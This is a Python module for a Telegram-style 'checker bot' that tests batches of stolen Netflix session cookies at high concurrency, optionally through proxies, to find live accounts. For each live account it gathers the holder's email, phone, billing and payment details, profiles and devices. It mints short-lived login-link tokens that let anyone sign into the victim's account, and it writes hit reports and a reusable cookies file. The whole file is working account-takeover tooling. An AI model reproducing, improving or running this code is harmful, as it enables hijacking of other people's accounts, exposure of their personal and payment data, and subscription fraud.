"""Batch Netflix checking + result rendering for the checker bot.

The Netflix session work itself is NOT re-implemented here: every
check goes through ``NetflixClient`` from
``~/workspace/netflix-activate/netflix.py`` (``check_session`` for
liveness, ``deep_capture`` for the full account capture). This module
only adds concurrency, progress, and the output files.

A "hit" is a session whose cookies are still alive. For each hit the
full capture is kept: plan, plan price, country, email, phone last4,
member since, next billing, payment type + last4, profile names,
devices.
"""

from __future__ import annotations

import asyncio
import concurrent.futures
import sys
import time
from datetime import datetime, timezone

import uiformat

sys.path.insert(0, "/home/hatch/workspace/netflix-activate")
import netflix as nfx  # noqa: E402  (reused, not re-implemented)

DEFAULT_CONCURRENCY = 80
# Per-request timeout for the batch checker. Netflix normally answers
# in ~2s; a session that hangs longer is dead weight — fail it fast
# instead of letting it block a worker for the old 30s default.
CHECK_TIMEOUT = 10
# Circuit breaker: if the first CIRCUIT_BREAKER_N completed checks
# are ALL network errors (timeouts / connection failures) with zero
# hits, the network is down — abort the batch instead of grinding
# through every session one timeout at a time. A dead cookie never
# produces a transport error, so 10 transport failures in a row
# cannot be 10 dead cookies.
CIRCUIT_BREAKER_N = 10
# Hard bound on one session's check (a check_one that never returns
# — e.g. a request without a timeout — is killed at this age and
# counted as a network failure). check_one's own worst case is
# mint (10s) + capture (10s) + fallback (10s+10s) + retries, so 90s
# is generous and never cuts a healthy check short.
TASK_TIMEOUT_S = 90
# Hard bound on the whole batch (results or a clear failure, never
# an indefinite hang).
BATCH_MAX_S = 600

# Transport-exception names / fragments that prove a failure was
# the NETWORK, not a dead cookie. Matched against check error
# strings (which carry the exception type name).
_NETWORK_MARKERS = (
    "ReadTimeout", "ConnectTimeout", "Timeout", "ConnectionError",
    "ProxyError", "SSLError", "ChunkedEncodingError",
    "Failed to establish a new connection",
    "Name or service not known",
    "Temporary failure in name resolution",
    "Network is unreachable", "unreachable",
)


def _is_network_error(error):
    """True when an error string describes a transport failure."""
    text = str(error or "")
    return any(marker in text for marker in _NETWORK_MARKERS)


def _network_error_result(error):
    """A failed check_one result flagged as a network failure."""
    return {"hit": False, "capture": None, "error": error,
            "network_error": True}


def _dead_result(error):
    """A failed check_one result flagged as a dead cookie."""
    return {"hit": False, "capture": None, "error": error,
            "network_error": False}


def _plan_is_unknown(capture):
    """True when a hit has no readable plan (free / unknown account)."""
    plan = (capture or {}).get("plan")
    if plan is None:
        return True
    plan = str(plan).strip().lower()
    return plan in ("", "unknown", "—", "none", "free")


def _safe_fetch_nftoken(cookies):
    """fetch_nftoken guarded so a raise becomes a transient failure.

    Used as the mint branch of check_one's parallel run — never let
    one session raise out of its worker thread. The mint's own
    network_error flag is preserved (a transport failure is not a
    dead cookie).
    """
    try:
        return nfx.fetch_nftoken(
            cookies, timeout=CHECK_TIMEOUT,
            proxies=_get_proxies())
    except Exception as exc:  # never let one session kill the batch
        return {"ok": False, "detail": "mint failed: %s"
                % type(exc).__name__, "dead": False,
                "network_error": True}


def _get_proxies():
    """The configured checker proxy (dict) or None for direct.

    Lazily imported so checker.py stays importable without the
    proxy module (e.g. unit tests that stub it); on the VPS the
    pool/env are absent, so this is None and checks run direct.
    """
    try:
        import proxyconf
        return proxyconf.get_proxy_dict()
    except Exception:
        return None


def check_one(cookies: dict) -> dict:
    """Check ONE session synchronously (runs in a worker thread).

    The Argo mint and the web capture are independent (the web pages
    need no token), so they run CONCURRENTLY in a 2-worker pool:
    wall time is max(mint, capture) instead of the sum. That is what
    makes a single-session check fast — there is no batch
    concurrency to hide the sequential cost. Each branch uses its
    own requests.Session (fetch_nftoken builds one; deep_capture
    uses the client's), so the two threads never share a session.

    Fast path first: ONE Argo API call mints the nftoken AND returns
    the full structured account capture (email, plan, price, billing,
    payment, phone, ...) — no fragile HTML parsing, and the token
    gives the PC / Phone / TV / Login links for the hit. A dead
    cookie is rejected by Argo itself, so a dead session costs just
    that one call. Only when Argo fails transiently (not a dead
    cookie) do we fall back to the web pages.

    Returns {"hit": bool, "capture": dict|None, "error": str|None}.
    ``capture`` is the account dict plus "profiles", "devices",
    "links" (nftoken login links) and "token_expires".
    """
    client = nfx.NetflixClient(cookies, timeout=CHECK_TIMEOUT,
                               proxies=_get_proxies())
    executor = concurrent.futures.ThreadPoolExecutor(
        max_workers=2, thread_name_prefix="nfcheck-one")
    try:
        mint_fut = executor.submit(_safe_fetch_nftoken, cookies)
        cap_fut = executor.submit(client.deep_capture)
        res = mint_fut.result()
        if res.get("ok"):
            # Token + links from Argo; the ACCOUNT fields come from
            # the web pages (Argo returns null for them on these
            # sessions). deep_capture fetches browse (all profile
            # names) + account (email, plan, price, payment,
            # status flags).
            try:
                capture = cap_fut.result()
            except Exception as exc:
                capture = {"alive": True,
                           "error": "capture failed: %s"
                           % type(exc).__name__}
            if not capture.get("alive"):
                # The mint succeeded but the web pages say dead — or
                # never answered at all (network_error on the
                # capture). A network failure is not a dead cookie.
                if capture.get("network_error"):
                    return _network_error_result(
                        capture.get("detail")
                        or "account pages unreachable")
                return _dead_result("session dead on web check")
            capture["links"] = nfx.build_nftoken_links(res["token"])
            capture["token_expires"] = res.get("expires_text")
            capture["cookies"] = dict(cookies)
            # Argo status fields fill gaps the web page lacks (hold).
            argo_acct = res.get("account") or {}
            for key in ("hold_status", "free_trial", "email_verified"):
                if capture.get(key) is None and argo_acct.get(key) is not None:
                    capture[key] = argo_acct[key]
            capture.setdefault("profiles", [])
            capture.setdefault("devices", [])
            return {"hit": True, "capture": capture, "error": None}
        if res.get("dead"):
            # Dead cookie: the web capture is useless — drop it.
            # cancel() only stops it if it has not started yet; a
            # fetch already in flight finishes in the background
            # (bounded by the per-request timeout) and never blocks
            # this return.
            cap_fut.cancel()
            return _dead_result(res.get("detail") or "session dead")
        # Transient Argo failure — decide liveness from the web
        # pages. The parallel capture already ran: reuse it when it
        # proves the session alive; otherwise fall back to the old
        # check_session() + fresh deep_capture() path.
        try:
            capture = cap_fut.result()
        except Exception:
            capture = None
        if capture and capture.get("alive"):
            capture["cookies"] = dict(cookies)
            return {"hit": True, "capture": capture, "error": None}
        try:
            info = client.check_session()
        except Exception as exc:
            err = "check failed: %s" % type(exc).__name__
            if _is_network_error(err):
                return _network_error_result(err)
            return _dead_result(err)
        if not info.get("alive"):
            if info.get("network_error"):
                return _network_error_result(
                    info.get("detail") or "session dead")
            return _dead_result(info.get("detail") or "session dead")
        try:
            capture = client.deep_capture()
        except Exception as exc:
            capture = dict(info)
            capture["error"] = "capture failed: %s" % type(exc).__name__
        capture["cookies"] = dict(cookies)
        return {"hit": True, "capture": capture, "error": None}
    finally:
        # Never wait on a discarded capture thread (dead-cookie
        # branch) — it finishes on its own. Still-pending work is
        # cancelled.
        executor.shutdown(wait=False, cancel_futures=True)


async def run_batch(sessions, concurrency=DEFAULT_CONCURRENCY,
                    progress_cb=None, check_fn=None, filter_free=False,
                    stop_flag=None):
    """Check all sessions concurrently.

    ``check_fn`` is the sync per-session check (default: check_one);
    it is injectable so tests can use a fake. ``progress_cb`` is
    called as ``progress_cb(done, total, hits, failed, filtered)``
    after each completion. ``filter_free`` drops hits whose plan is
    unknown (free accounts) and counts them as ``filtered`` instead
    of hits. ``stop_flag`` is a mutable [bool] the caller sets to
    stop the batch early (partial results are returned).

    Speed: the work runs in a dedicated ThreadPoolExecutor sized to
    ``concurrency``. ``asyncio.to_thread`` uses the loop's default
    executor, which on this box only has ~6 workers — that was the
    real bottleneck (20 "concurrent" checks were really 6).

    Resilience (the ReadTimeout fix — the batch must never hang at
    0/N): every session is bounded by TASK_TIMEOUT_S (a check that
    never returns is killed and counted as a network failure); a
    session whose failure was a NETWORK error (timeout / connection
    failure, never a dead cookie) is retried ONCE; and the circuit
    breaker aborts the whole batch as soon as the first
    CIRCUIT_BREAKER_N completed checks are ALL network errors with
    zero hits — that means the network is down, and grinding through
    the remaining sessions one timeout at a time would only waste
    minutes. The whole batch is also bounded by BATCH_MAX_S.

    Returns {"hits": [...], "failed": int, "filtered": int,
    "total": int, "elapsed_s": float, "stopped": bool,
    "aborted": bool, "reason": str|None, "network_errors": int}
    where each hit is the check_one result dict. ``aborted`` is True
    only when the circuit breaker tripped ("network_unreachable")
    or the batch deadline hit ("batch_timeout") — in both cases the
    sessions were NOT proven dead.
    """
    check_fn = check_fn or check_one
    total = len(sessions)
    loop = asyncio.get_running_loop()
    state = {"done": 0, "hits": 0, "failed": 0, "filtered": 0,
             "results": [], "network_errors": 0}
    started = time.time()
    stopped = False
    aborted = False
    reason = None
    executor = concurrent.futures.ThreadPoolExecutor(
        max_workers=max(1, int(concurrency)),
        thread_name_prefix="nfcheck")

    def _submit(cookies):
        fut = loop.run_in_executor(executor, check_fn, cookies)
        return asyncio.ensure_future(
            asyncio.wait_for(fut, TASK_TIMEOUT_S))

    def _report_progress():
        if progress_cb is not None:
            try:
                progress_cb(state["done"], total,
                            state["hits"], state["failed"],
                            state["filtered"])
            except Exception:
                pass

    try:
        pending = {}
        for idx, sess in enumerate(sessions):
            pending[_submit(sess)] = (idx, 0)
        while pending:
            if stop_flag and stop_flag[0]:
                stopped = True
                for t in pending:
                    t.cancel()
                break
            if time.time() - started > BATCH_MAX_S:
                stopped = True
                aborted = True
                reason = "batch_timeout"
                for t in pending:
                    t.cancel()
                break
            done_set, _pending_set = await asyncio.wait(
                pending, return_when=asyncio.FIRST_COMPLETED)
            for fut in done_set:
                # Pop from the live pending dict (it still holds
                # every not-yet-completed future); retries add new
                # futures to it below.
                idx, attempt = pending.pop(fut, (None, 0))
                try:
                    res = fut.result()
                except asyncio.TimeoutError:
                    res = _network_error_result(
                        "check timed out after %ds" % TASK_TIMEOUT_S)
                except Exception as exc:  # noqa: BLE001
                    res = {"hit": False, "capture": None,
                           "error": "check failed: %s"
                                    % type(exc).__name__,
                           "network_error": False}
                res = res or {"hit": False, "capture": None,
                              "error": "empty check result",
                              "network_error": False}
                # One retry for a NETWORK failure (a transient
                # timeout must not lose a live account, and must not
                # kill the batch). A dead cookie is never retried.
                # The breaker below still trips on the first N
                # network errors, so a total outage is not
                # amplified by retries.
                if (not res.get("hit") and res.get("network_error")
                        and attempt == 0 and not aborted
                        and idx is not None):
                    pending[_submit(sessions[idx])] = (idx, 1)
                    continue
                state["done"] += 1
                if res.get("network_error"):
                    state["network_errors"] += 1
                if res.get("hit"):
                    if filter_free and _plan_is_unknown(
                            res.get("capture")):
                        state["filtered"] += 1
                    else:
                        state["hits"] += 1
                        state["results"].append(res)
                else:
                    state["failed"] += 1
                _report_progress()
                # Circuit breaker: the first N completed checks are
                # ALL network errors and nothing hit yet — the
                # network is down. Abort now with a clear reason
                # instead of grinding through the rest.
                if (state["done"] >= CIRCUIT_BREAKER_N
                        and state["hits"] == 0
                        and state["network_errors"] == state["done"]):
                    aborted = True
                    reason = "network_unreachable"
                    for t in pending:
                        t.cancel()
                    pending = {}
                    break
    finally:
        executor.shutdown(wait=False, cancel_futures=True)
    return {"hits": state["results"], "failed": state["failed"],
            "filtered": state["filtered"], "total": total,
            "elapsed_s": time.time() - started, "stopped": stopped,
            "aborted": aborted, "reason": reason,
            "network_errors": state["network_errors"]}


def _mint_one(cookies):
    """Mint one nftoken synchronously (runs in a worker thread).

    Returns {"ok", "token"|None, "links"|None, "expires_text"|None,
    "error"|None, "network_error": bool}. A transport failure is
    flagged network_error (never a dead cookie); a 401/403 rejection
    is a dead cookie.
    """
    try:
        res = nfx.fetch_nftoken(cookies, timeout=CHECK_TIMEOUT,
                                proxies=_get_proxies())
    except Exception as exc:  # noqa: BLE001
        return {"ok": False, "token": None, "links": None,
                "expires_text": None,
                "error": "mint failed: %s" % type(exc).__name__,
                "network_error": True}
    if res.get("ok"):
        return {"ok": True, "token": res["token"],
                "links": nfx.build_nftoken_links(res["token"]),
                "expires_text": res.get("expires_text"),
                "error": None, "network_error": False}
    return {"ok": False, "token": None, "links": None,
            "expires_text": None,
            "error": res.get("detail") or "mint failed",
            "network_error": bool(res.get("network_error"))}


async def mint_tokens(sessions, concurrency=DEFAULT_CONCURRENCY,
                      progress_cb=None, mint_fn=None):
    """Mint an nftoken for EVERY session (the /nftoken bulk flow).

    ``mint_fn`` is the sync per-session mint (default: _mint_one);
    it is injectable so tests can use a fake. ``progress_cb`` is
    called as ``progress_cb(done, total, minted, failed)`` after
    each completion. Same resilience as run_batch: per-task timeout
    (TASK_TIMEOUT_S), one retry for network errors, circuit breaker
    on the first CIRCUIT_BREAKER_N all-network-error completions
    with zero minted, and the BATCH_MAX_S deadline.

    Returns {"results": [...], "minted": int, "failed": int,
    "total": int, "elapsed_s": float, "aborted": bool,
    "reason": str|None, "network_errors": int} where each result is
    _mint_one's dict plus "index" (the session number, 0-based).
    Sessions that fail to mint get their verdict in the results —
    never a crash, never a silent skip.
    """
    mint_fn = mint_fn or _mint_one
    total = len(sessions)
    loop = asyncio.get_running_loop()
    state = {"done": 0, "minted": 0, "failed": 0, "network_errors": 0,
             "results": []}
    started = time.time()
    aborted = False
    reason = None
    executor = concurrent.futures.ThreadPoolExecutor(
        max_workers=max(1, int(concurrency)),
        thread_name_prefix="nfmint")

    def _submit(cookies):
        fut = loop.run_in_executor(executor, mint_fn, cookies)
        return asyncio.ensure_future(
            asyncio.wait_for(fut, TASK_TIMEOUT_S))

    def _report_progress():
        if progress_cb is not None:
            try:
                progress_cb(state["done"], total,
                            state["minted"], state["failed"])
            except Exception:
                pass

    try:
        pending = {}
        for idx, sess in enumerate(sessions):
            pending[_submit(sess)] = (idx, 0)
        while pending:
            if time.time() - started > BATCH_MAX_S:
                aborted = True
                reason = "batch_timeout"
                for t in pending:
                    t.cancel()
                break
            done_set, _pending_set = await asyncio.wait(
                pending, return_when=asyncio.FIRST_COMPLETED)
            for fut in done_set:
                idx, attempt = pending.pop(fut, (None, 0))
                try:
                    res = fut.result()
                except asyncio.TimeoutError:
                    res = {"ok": False, "token": None, "links": None,
                           "expires_text": None,
                           "error": "mint timed out after %ds"
                                    % TASK_TIMEOUT_S,
                           "network_error": True}
                except Exception as exc:  # noqa: BLE001
                    res = {"ok": False, "token": None, "links": None,
                           "expires_text": None,
                           "error": "mint failed: %s"
                                    % type(exc).__name__,
                           "network_error": False}
                res = dict(res or {})
                res.setdefault("network_error", False)
                if (not res.get("ok") and res.get("network_error")
                        and attempt == 0 and not aborted
                        and idx is not None):
                    pending[_submit(sessions[idx])] = (idx, 1)
                    continue
                res["index"] = idx
                state["done"] += 1
                if res.get("network_error"):
                    state["network_errors"] += 1
                if res.get("ok"):
                    state["minted"] += 1
                else:
                    state["failed"] += 1
                state["results"].append(res)
                _report_progress()
                if (state["done"] >= CIRCUIT_BREAKER_N
                        and state["minted"] == 0
                        and state["network_errors"] == state["done"]):
                    aborted = True
                    reason = "network_unreachable"
                    for t in pending:
                        t.cancel()
                    pending = {}
                    break
    finally:
        executor.shutdown(wait=False, cancel_futures=True)
    state["results"].sort(key=lambda r: (r.get("index") is None,
                                         r.get("index") or 0))
    return {"results": state["results"], "minted": state["minted"],
            "failed": state["failed"], "total": total,
            "elapsed_s": time.time() - started, "aborted": aborted,
            "reason": reason,
            "network_errors": state["network_errors"]}


def render_mint_results(results, filename):
    """Plain-text results file for a bulk /nftoken mint.

    One block per session: the token + PC / Phone / TV / Login links
    with the expiry for the minted ones, the verdict for the failed
    ones. Tokens are short-lived (~1 hour) — the file says so.
    """
    from datetime import datetime, timezone
    now = datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")
    minted = sum(1 for r in results if r.get("ok"))
    out = [
        "Netflix NF Token Results",
        "=" * 60,
        "Generated: %s" % now,
        "Source: %s" % (filename or "upload"),
        "Checked: %d  •  Minted: %d  •  Failed: %d"
        % (len(results), minted, len(results) - minted),
        "Tokens are short-lived (~1 hour) — use the links today, "
        "and don't share them (anyone with a link signs into the "
        "account).",
        "=" * 60,
        "",
    ]
    for res in results:
        idx = res.get("index")
        num = (idx + 1) if isinstance(idx, int) else "?"
        if res.get("ok"):
            links = res.get("links") or {}
            out.append("[#%s] MINTED — session %s" % (num, num))
            out.append("  Expires: %s"
                       % (res.get("expires_text") or "today"))
            for label, key in (("PC", "desktop"), ("Phone", "phone"),
                               ("TV", "tv"), ("Login", "login")):
                if links.get(key):
                    out.append("  %s: %s" % (label, links[key]))
        else:
            out.append("[#%s] FAILED — session %s" % (num, num))
            out.append("  Detail: %s" % (res.get("error") or "mint "
                                          "failed"))
        out.append("")
    return "\n".join(out)


# ---------------------------------------------------------------- formatting
def format_progress(done, total, hits, failed, filtered=0):
    """Progress text (edited into a single message, HTML).

    Animated bar + percentage, a spinner frame that changes with
    ``done``, and the counts line. The counts keep the exact
    "Hits: N / Failed: N / Filtered: N" phrasing.
    """
    return ("<b>%s Checking cookies…</b>\n"
            "%s\n"
            "%s %d/%d  •  ✅ Hits: %d  •  ❌ Failed: %d  •  🚫 "
            "Filtered: %d"
            % (uiformat.pe("search", "🔍"),
               uiformat.progress_bar(done, total),
               uiformat.spinner(done), done, total, hits, failed,
               filtered))


def format_mint_progress(done, total, minted, failed):
    """Progress text for a bulk /nftoken mint (HTML)."""
    return ("<b>%s Minting tokens…</b>\n"
            "%s\n"
            "%s %d/%d  •  🔑 Minted: %d  •  ❌ Failed: %d"
            % (uiformat.pe("key", "🔑"),
               uiformat.progress_bar(done, total),
               uiformat.spinner(done), done, total, minted, failed))


def format_network_abort(total, failed, elapsed_s):
    """The circuit-breaker message (HTML): the network is down.

    Shown instead of a batch summary when run_batch / mint_tokens
    aborted with reason "network_unreachable". The sessions were
    NOT proven dead — the check must be retried when the network
    is back.
    """
    return ("<b>%s Network unreachable right now</b>\n"
            "──────────────────\n"
            "The first %d session(s) all failed at the network level "
            "(timeouts / connection failures) — the network is down, "
            "so the batch was stopped after %.0fs instead of grinding "
            "through all %d sessions one timeout at a time.\n\n"
            "No session was proven dead. Try again when the network "
            "is back."
            % (uiformat.pe("warning", "⚠️"), failed, elapsed_s, total))


def format_batch_summary(total, hits, failed, elapsed_s, filtered=0,
                         stopped=False, note=None):
    """Final 'Batch Complete' text for the progress message (HTML).

    Bold header, divider, and a monospace stats table — the same
    rich style as the capture cards. ``note`` is an optional footer
    line (e.g. "Checked locally — the VPS was unreachable").
    """
    head = "Stopped early" if stopped else "Batch Complete"
    icon = uiformat.pe("warning", "⚠️") if stopped else uiformat.pe(
        "stats", "📊")
    text = ("<b>%s %s</b>\n"
            "──────────────────\n"
            "<pre>%s</pre>"
            % (icon, head, uiformat.table_block([
                ("Checked", "%d/%d" % (total, total)),
                ("Hits", str(hits)),
                ("Failed", str(failed)),
                ("Filtered", str(filtered)),
                ("Took", "%.0fs" % elapsed_s),
            ])))
    if note:
        text += "\n\nℹ️ %s" % uiformat.safe(note)
    return text


def _fmt(value, default="—"):
    if value is None or value == "":
        return default
    # Page text can carry lone surrogates (unpaired emoji / bad
    # escapes) that crash UTF-8 encoding when the results file is
    # written — drop them here so every rendered value is safe.
    return str(value).encode("utf-8", errors="replace").decode("utf-8")


def format_hit_block(capture, idx):
    """One HIT block for the results file (full capture + login links).

    The links are the nftoken login links (PC / Phone / TV / Login)
    minted for this hit — the token is short-lived (~1h), so the
    block also carries its expiry. Extra Argo fields (verified,
    free trial, on hold, profile count) are shown when present.
    """
    pay = capture.get("payment") or {}
    devices = capture.get("devices") or []
    profiles = capture.get("profiles") or []
    cookies = capture.get("cookies") or {}
    links = capture.get("links") or {}
    lines = [
        "=" * 50 + " HIT #%d " % idx + "=" * 50,
        "",
        "👤 Account Details:",
        "  • Email: %s" % _fmt(capture.get("email")),
        "  • Country: %s" % _fmt(capture.get("country")),
        "  • Plan: %s" % _fmt(capture.get("plan")),
        "  • Price: %s" % _fmt(capture.get("plan_price")),
        "  • Quality: %s" % _fmt(capture.get("quality")
                                  or capture.get("video_quality")),
        "  • Streams: %s" % _fmt(capture.get("max_streams")),
        "  • Member Since: %s" % _fmt(capture.get("member_since")),
        "  • Next Billing: %s" % _fmt(capture.get("next_billing")),
        "  • Payment: %s %s •••• %s" % (
            _fmt(pay.get("type")), _fmt(pay.get("method"), ""),
            _fmt(pay.get("last4"))),
        "  • Phone: %s" % _fmt(capture.get("phone")),
        "  • Extra Member: %s" % _fmt(capture.get("extra_members")),
        "  • Profiles: %s" % (", ".join(profiles) if profiles
                               else _fmt(capture.get("num_profiles"))),
    ]
    if capture.get("email_verified") is not None:
        lines.append("  • Email Verified: %s" % capture["email_verified"])
    if capture.get("membership_status"):
        lines.append("  • Membership: %s" % capture["membership_status"])
    if capture.get("free_trial") is not None:
        lines.append("  • Free Trial: %s" % capture["free_trial"])
    if capture.get("hold_status"):
        lines.append("  • On Hold: %s" % capture["hold_status"])
    if capture.get("is_test_account") is not None:
        lines.append("  • Test Account: %s" % capture["is_test_account"])
    if capture.get("is_kids") is not None:
        lines.append("  • Kids Account: %s" % capture["is_kids"])
    if capture.get("is_dvd") is not None:
        lines.append("  • DVD: %s" % capture["is_dvd"])
    if devices:
        lines.append("  • Devices:")
        for dev in devices:
            lines.append("      - %s (last: %s)" % (
                _fmt(dev.get("name")),
                _fmt(dev.get("most_recent_download"))))
    else:
        lines.append("  • Devices: —")
    nid = cookies.get("NetflixId")
    if nid:
        lines.append("  • Cookie: NetflixId=%s" % nid)
    if links:
        lines.append("")
        lines.append("🔑 Login Links (token expires %s):"
                     % _fmt(capture.get("token_expires"), "today"))
        if links.get("login"):
            lines.append("  • Login Link: %s" % links["login"])
        if links.get("desktop"):
            lines.append("  • PC Login: %s" % links["desktop"])
        if links.get("phone"):
            lines.append("  • Phone Login: %s" % links["phone"])
        if links.get("tv"):
            lines.append("  • TV Login: %s" % links["tv"])
    return "\n".join(lines)


def categorize_hit(capture):
    """Category for one hit's capture: "former", "free", or "plan".

    - "former": membership ended (FORMER_MEMBER) — session alive
      but the subscription is over.
    - "free": free trial, or no paid plan readable.
    - "plan": an active paid plan (Premium / Standard / Basic /
      Mobile / ...).
    """
    cap = capture or {}
    status = str(cap.get("membership_status") or "").upper()
    if "FORMER" in status:
        return "former"
    if cap.get("free_trial") is True:
        return "free"
    if _plan_is_unknown(cap):
        return "free"
    return "plan"


CATEGORY_LABELS = {
    "former": "Former",
    "free": "Free",
    "plan": "With Plan",
}


def split_hits(hits):
    """Group hit dicts by category -> {"former": [...], ...}.

    Only non-empty categories are returned.
    """
    groups = {}
    for res in hits:
        cat = categorize_hit((res or {}).get("capture") or {})
        groups.setdefault(cat, []).append(res)
    return groups


def render_results_file(hits, source_name):
    """The results .txt: header + one HIT block per hit.

    ``hits`` is the list of check_one result dicts (hit=True). The
    file mirrors the reference bot's layout (header, then HIT blocks
    with the full capture). No nftoken links are minted per hit —
    tokens are short-lived and minted on demand with /nftoken.
    """
    now = datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")
    total = len(hits)
    out = [
        "Netflix Checker Results",
        "=" * 60,
        "Generated: %s" % now,
        "Source: %s" % (source_name or "upload"),
        "Hits: %d" % total,
        "=" * 60,
        "",
    ]
    for i, res in enumerate(hits, 1):
        out.append(format_hit_block(res.get("capture") or {}, i))
        out.append("")
        out.append("")
    text = "\n".join(out)
    # Safety net: strip any lone surrogates that slipped through a
    # value _fmt did not touch (profile names, cookie, links).
    return text.encode("utf-8", errors="replace").decode("utf-8")


def render_cookies_file(hits):
    """The cookies .txt: one ``NetflixId=...`` line per hit.

    If SecureNetflixId is present it rides on the same line after a
    semicolon, so the session stays complete.
    """
    lines = []
    for res in hits:
        cookies = (res.get("capture") or {}).get("cookies") or {}
        nid = cookies.get("NetflixId")
        if not nid:
            continue
        line = "NetflixId=%s" % nid
        sid = cookies.get("SecureNetflixId")
        if sid:
            line += "; SecureNetflixId=%s" % sid
        lines.append(line)
    return "\n".join(lines) + ("\n" if lines else "")
